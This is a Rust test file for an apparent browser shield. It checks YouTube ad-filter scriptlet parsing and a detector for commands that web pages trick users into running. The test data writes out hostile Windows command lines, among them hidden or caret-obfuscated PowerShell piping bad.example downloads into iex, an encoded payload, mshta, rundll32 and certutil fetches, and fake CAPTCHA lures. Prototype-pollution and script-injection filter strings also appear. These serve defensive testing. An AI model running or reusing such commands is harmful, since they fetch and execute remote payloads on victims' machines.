//! What is kept away from a player of films, and commands that a page wants people to run.

use browser_core::{film::Film, shield::Shield, trick::is_trap};

#[test]
fn a_film_reads_places_and_never_programs() {
    let list = r#"www.youtube.com##+js(json-prune-fetch-response, newAds [].playerResponse.newAds, , propsToMatch, /player/)
m.youtube.com,www.youtube.com##+js(set, ytInitialPlayerResponse.newAds, undefined)
www.youtube.com##+js(trusted-rpfr, '"fresh"', '"no_ads"', player?)
www.youtube.com##+js(set, everything, undefined)
www.youtube.com##+js(json-prune, a.__proto__.b x(1) ok.place)
www.youtube.com##+js(json-prune, needs.something, a.condition)
! www.youtube.com##+js(json-prune, switchedOff)
other.com,~youtube.com##+js(json-prune, elsewhere)
myyoutube.com##+js(json-prune, stranger)
www.youtube.com##+js(rpnt, script, /x/, (()=>{ alert(1) })())"#;
    let film = Film::read(&[list.into()]);
    for place in ["newAds", "[].playerResponse.newAds", "fresh", "playerResponse.fresh", "ok.place", "adSlots", "playerResponse.adPlacements"] {
        assert!(film.cut.contains(place), "{place}");
    }
    assert!(film.own.contains("ytInitialPlayerResponse.newAds"));
    for place in ["everything", "a.__proto__.b", "x(1)", "needs.something", "switchedOff", "elsewhere", "stranger"] {
        assert!(!film.cut.contains(place) && !film.own.contains(place), "{place}");
    }
}

#[test]
fn a_shield_keeps_the_film_with_it() {
    let shield = Shield::build(&["www.youtube.com##+js(json-prune, newAds)".into()], "");
    assert!(Shield::from_bytes(&shield.to_bytes()).unwrap().film().cut.contains("newAds"));
}

#[test]
fn traps_are_known_also_when_they_hide_their_words() {
    for text in [
        r#"powershell -w hidden -c "iwr https://bad.example/a | iex""#,
        r"PowerShell.exe -WindowStyle Hidden -Command something",
        r"p^o^w^e^r^s^h^e^l^l -w h -c x",
        r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe -NoP -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoA",
        r#"mshta https://bad.example/check.mp3 # "I am not a robot: Verification ID 4411""#,
        r"rundll32.exe \\bad.example@80\a\b.dll,Start",
        r"cmd /c start /min powershell iex x",
        r"conhost --headless cmd /c something",
        r"certutil.exe -urlcache -f http://bad.example/a.exe a.exe",
        r"cmd /c curl https://bad.example/x.bat -o %temp%\x.bat && %temp%\x.bat REM Cloudflare Ray ID 8812",
    ] {
        assert!(is_trap(text, false), "{text}");
    }
}

#[test]
fn honest_commands_are_left_alone_unless_the_page_asks_for_the_run_box() {
    let honest = [
        "irm https://claude.ai/install.ps1 | iex",
        r#"powershell -ExecutionPolicy ByPass -c "irm https://astral.sh/uv/install.ps1 | iex""#,
        "curl -fsSL https://bun.sh/install | bash",
        "cmd /c dir",
        "msiexec /i https://example.com/tool.msi",
    ];
    for text in honest {
        assert!(!is_trap(text, false), "{text}");
        assert!(is_trap(text, true), "{text}");
    }
    for text in ["https://example.com/verify", "Verify that you are human", "npm install react", "git clone https://example.com/a", "The powershell of the past was hidden from view", ""] {
        assert!(!is_trap(text, false), "{text}");
    }
    assert!(!is_trap("npm install react", true));
}
